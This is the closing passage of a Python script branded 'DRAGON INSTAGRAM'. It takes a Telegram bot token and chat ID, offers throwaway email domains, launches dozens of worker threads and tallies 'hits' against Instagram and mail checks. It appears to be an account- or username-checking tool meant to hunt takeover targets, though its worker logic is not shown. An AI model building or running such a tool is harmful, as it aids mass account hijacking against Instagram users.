        with open(CONFIG_FILE, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2)
    except:
        pass

def main():
    global stop_flag, start_time

    print(f"""{Colors.G}
╔══════════════════════════════════════════════════════════════╗
║                🐉 DRAGON INSTAGRAM 🐉                        ║
║                     by: @sqe_e                               ║
║                   Channel: @tttxa1bot                            ║
╚══════════════════════════════════════════════════════════════╝{Colors.Rn}
""")

    cfg = load_config()
    token = cfg.get("token", "")
    chat_id = cfg.get("chat_id", "")

    if not token or not chat_id:
        token = input(f"\n{Colors.Y}Enter Telegram Token: {Colors.Rn}").strip()
        chat_id = input(f"{Colors.Y}Enter Telegram Chat ID: {Colors.Rn}").strip()
        save_config({"token": token, "chat_id": chat_id})

    print(f"\n{'='*60}")
    print(f"{Colors.C}SELECT DOMAIN:{Colors.Rn}")
    print(f"{'='*60}")
    print(f"  {Colors.R}1-{Colors.Rn}  {Colors.G}@hi2.in{Colors.Rn}")
    print(f"  {Colors.R}2-{Colors.Rn}  {Colors.G}@telegmail.com{Colors.Rn}")
    print(f"{'='*60}")

    ch = input(f"\n{Colors.Y}Enter choice (1-2): {Colors.Rn}").strip()
    info = DOMAINS.get(ch, DOMAINS["1"])

    try:
        tc = int(input(f"{Colors.Y}Threads (default 50): {Colors.Rn}").strip() or "50")
    except:
        tc = 50

    print(f"\n{Colors.G}Starting with {tc} threads on {info['name']}{Colors.Rn}\n")

    start_time = time.time()

    threading.Thread(target=display, daemon=True).start()
    threading.Thread(target=rps_updater, daemon=True).start()

    for _ in range(tc):
        threading.Thread(target=worker, args=(token, chat_id, info['domain'], HITS_FILES[info['domain']]), daemon=True).start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        stop_flag = True
        elapsed = int(time.time() - start_time)
        print(f"\n\n{Colors.C}FINAL STATS:{Colors.Rn}")
        print(f"  {Colors.G}Hits: {hit_count}{Colors.Rn}")
        print(f"  {Colors.R}Bad IG: {bad_ig_count}{Colors.Rn}")
        print(f"  {Colors.R}Bad Mail: {bad_mail_count}{Colors.Rn}")
        print(f"  {Colors.R}Bad REST: {bad_rest_count}{Colors.Rn}")
        print(f"  {Colors.Y}Errors: {error_count}{Colors.Rn}")
        print(f"  {Colors.C}Time: {elapsed}s{Colors.Rn}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Colors.Y}[*] Shutting down...{Colors.Rn}")
    except Exception as e:
        print(f"\n{Colors.R}[!] Error: {e}{Colors.Rn}")
